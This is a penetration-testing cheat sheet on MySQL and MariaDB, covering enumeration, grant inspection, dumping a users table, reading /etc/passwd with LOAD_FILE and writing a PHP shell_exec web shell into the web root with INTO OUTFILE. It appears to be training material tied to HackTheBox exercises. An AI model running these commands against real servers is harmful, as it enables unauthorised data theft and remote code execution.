---
title: "MySQL and MariaDB Cheat Sheet: Grants, File Reads and Writes"
description: "MySQL and MariaDB enumeration, FILE privileges, LOAD_FILE, INTO OUTFILE and web execution prerequisites."
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---
# MySQL & MariaDB

<p><i class="fa-database" style="color:orange;">:database:</i> <strong>3306/TCP</strong></p>

**Port details:** 3306/TCP classic protocol; 33060/TCP is a separate MySQL X Protocol endpoint

## Quick start

{% code title="Identify MySQL and connect with a password prompt" overflow="wrap" %}
```bash
TARGET=192.0.2.10
PORT=3306
USER=analyst

nmap -sV -p "$PORT" --script mysql-info "$TARGET"
mysql --protocol=TCP -h "$TARGET" -P "$PORT" -u "$USER" -p
```
{% endcode %}


<details open>

<summary>Identity, grants and application data</summary>

`USER()` is the connecting identity; `CURRENT_USER()` is the matched privilege account. Inspect grants before choosing a file or execution technique.

{% code title="SQL: inspect identity, privileges and file restrictions" overflow="wrap" %}
```sql
SELECT VERSION(), USER(), CURRENT_USER();
SHOW GRANTS;
SHOW VARIABLES LIKE 'secure_file_priv';
SHOW DATABASES;
```
{% endcode %}

{% code title="SQL: inspect one discovered database and table" overflow="wrap" %}
```sql
USE appdb;
SHOW TABLES;
DESCRIBE users;
SELECT * FROM users LIMIT 10;
```
{% endcode %}

</details>

<details open>

<summary>Server-side file read and write</summary>

Reads need FILE, an allowed full path, OS read permission and a size below `max_allowed_packet`. Writes also need OS write permission and a new filename. `secure_file_priv` restricts the directory; NULL disables file operations. NULL from LOAD_FILE does not identify which check failed. Remove the marker afterward.

{% code title="SQL: read a file using LOAD_FILE" overflow="wrap" %}
```sql
SELECT LOAD_FILE('/etc/passwd');
```
{% endcode %}

{% code title="SQL: write a marker to an allowed directory" overflow="wrap" %}
```sql
SELECT 'mysql-audit' INTO OUTFILE '/var/lib/mysql-files/mysql-audit.txt';
```
{% endcode %}

</details>

<details open>

<summary>When a file write becomes code execution</summary>

This PHP proof requires an allowed writable web path and an active PHP handler. Request its mapped URL, confirm the output and delete the file. OUTFILE alone is not RCE. UDF loading is separate and additionally depends on plugin-directory access, compatible binaries and function-creation rights.

{% code title="SQL: write a minimal PHP execution proof" overflow="wrap" %}
```sql
SELECT '<?php echo shell_exec("id"); ?>' INTO OUTFILE '/var/www/html/mysql-audit.php';
```
{% endcode %}

</details>

## Troubleshooting

| Symptom | Check next |
| --- | --- |
| Access denied for user@host | Check the account host restriction, authentication plugin and password. |
| LOAD_FILE returns NULL | Check FILE privilege, full path, secure_file_priv, size and OS permissions. |
| The file is written but no code runs | Check HTTP mapping, extension handling and application runtime; a database write alone does not create an execution path. |

## References and next steps

- [MySQL LOAD_FILE requirements](https://dev.mysql.com/doc/refman/8.4/en/string-functions.html#function_load-file)
- [MySQL INTO OUTFILE behavior](https://dev.mysql.com/doc/refman/8.4/en/select-into.html)
- [MySQL FILE privilege](https://dev.mysql.com/doc/refman/8.4/en/privileges-provided.html#priv_file)
- [File reads in SQL injection: Union](../hackthebox/linux-medium/union-hackthebox-writeup.md)
- [HTB Academy file read/write examples](../hackthebox/academy-htb/web-penetration-tester/sql-injection-fundamentals.md)
